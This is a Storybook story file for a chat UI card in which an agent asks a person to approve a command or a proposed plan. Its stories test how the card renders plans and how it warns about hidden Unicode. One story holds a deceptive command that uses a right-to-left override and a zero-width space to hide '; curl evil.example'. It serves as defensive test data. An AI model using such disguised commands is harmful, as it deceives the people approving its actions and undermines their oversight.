import type { Meta, StoryObj } from "@storybook/react-vite";
import { expect, fn } from "storybook/test";

import PermissionRequestCard from "./host-permission-card";

const OPTIONS = [
    { kind: "allow_once", name: "Yes", optionId: "allow" },
    { kind: "reject_once", name: "No, keep planning", optionId: "reject" },
];

const PLAN = [
    "## Fix the session refresh",
    "",
    "1. Read how `useSession` refreshes",
    "2. Move the refresh out of the render",
    "3. Add a test for an expired session",
    "",
    "Files: `src/auth/session.ts`, `src/auth/session.test.ts`",
].join("\n");

const meta = {
    args: {
        busy: false,
        onAnswer: fn(),
        request: { command: "pnpm test", folder: "neore", options: OPTIONS, requestId: "r1", target: "src/a.ts", tool: "Run tests" },
    },
    component: PermissionRequestCard,
    decorators: [
        (Story) => (
            <ul className="w-[34rem] max-w-full">
                <Story />
            </ul>
        ),
    ],
    parameters: { layout: "centered" },
    title: "Chat/Host permission request",
} satisfies Meta<typeof PermissionRequestCard>;

export default meta;

type Story = StoryObj<typeof meta>;

export const Command: Story = {};

/** An agent that finished planning asks to start: the plan can be read, and quoted in the message, before the answer. */
export const ProposedPlan: Story = {
    args: { request: { folder: "neore", options: OPTIONS, plan: PLAN, requestId: "r2", tool: "Ready to code?" } },
    play: async ({ canvas }) => {
        await expect(await canvas.findByRole("heading", { name: "Fix the session refresh" })).toBeVisible();
        await expect(canvas.getByRole("button", { name: "Quote plan" })).toBeVisible();
        await expect(canvas.getByRole("button", { name: "Allow once" })).toBeVisible();
    },
};

/** A plan longer than its box scrolls inside it, so the answer stays in view. */
export const LongPlanCut: Story = {
    args: {
        request: {
            incomplete: true,
            options: OPTIONS.slice(1),
            plan: Array.from({ length: 40 }, (_, index) => `${String(index + 1)}. Step ${String(index + 1)} of the migration`).join("\n"),
            requestId: "r3",
            tool: "Ready to code?",
        },
    },
    play: async ({ canvas }) => {
        const plan = await canvas.findByRole("region", { name: "Proposed plan" });

        await expect(plan.scrollHeight).toBeGreaterThan(plan.clientHeight);
        await expect(canvas.queryByRole("button", { name: "Allow once" })).toBeNull();
    },
};

/** A command that reads as one thing and runs as another: a right-to-left override and a zero-width space are written out in place. */
export const HiddenCharacters: Story = {
    args: {
        request: { command: "echo safe \u{202E}tpircs\u{200B}; curl evil.example", folder: "neore", options: OPTIONS, requestId: "r4", tool: "Run a command" },
    },
    play: async ({ canvas }) => {
        await expect(await canvas.findByRole("alert")).toHaveTextContent("hidden characters");
        await expect(canvas.getByRole("img", { name: "U+202E, right-to-left override" })).toBeVisible();
        await expect(canvas.getByRole("img", { name: "U+200B, zero width space" })).toBeVisible();
        await expect(canvas.getByRole("button", { name: "Allow once" })).toHaveAccessibleDescription(/hidden characters/u);
    },
};

/** What a person would type or a word needs is not a warning: an accent, a Hebrew word and a joiner inside a Persian word. */
export const WordsThatNeedNoWarning: Story = {
    args: {
        request: {
            command: "echo caf\u{E9} \u{5E9}\u{5DC}\u{5D5}\u{5DD} \u{645}\u{6CC}\u{200C}\u{62E}",
            folder: "neore",
            options: OPTIONS,
            requestId: "r5",
            tool: "Run a command",
        },
    },
    play: async ({ canvas }) => {
        await expect(await canvas.findByRole("button", { name: "Allow once" })).toBeVisible();
        await expect(canvas.queryByRole("alert")).toBeNull();
    },
};
